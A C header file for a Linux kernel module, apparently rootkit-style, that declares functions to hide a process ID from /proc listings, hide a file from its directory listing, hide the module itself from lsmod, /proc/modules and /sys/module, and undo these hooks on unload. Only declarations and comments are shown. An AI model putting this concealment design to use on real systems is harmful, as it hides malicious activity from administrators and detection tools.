#ifndef MEMKERNEL_HIDE_H
#define MEMKERNEL_HIDE_H

#include <linux/kernel.h>
#include <linux/types.h>

/* Hide a pid from /proc enumeration (ls/ps/readdir). enable=0 unhides it.
 * Hiding is from directory listing only; a direct open of /proc/<pid> still works. */
int memk_hide_process(pid_t pid, int enable);

/* Hide the basename of `path` from its parent directory's listing. enable=0 unhides it. */
int memk_hide_file(const char *path, int enable);

/* Hide this module from /proc/modules, lsmod and /sys/module. enable=0 undoes it (needed before the
 * module can be removed). The taint bit is left as is (clearing it would need the KASLR slide). */
int memk_hide_module(int enable);

/* Restore every hooked directory and drop all rules. Called on module unload. */
void memk_hide_cleanup(void);

#endif
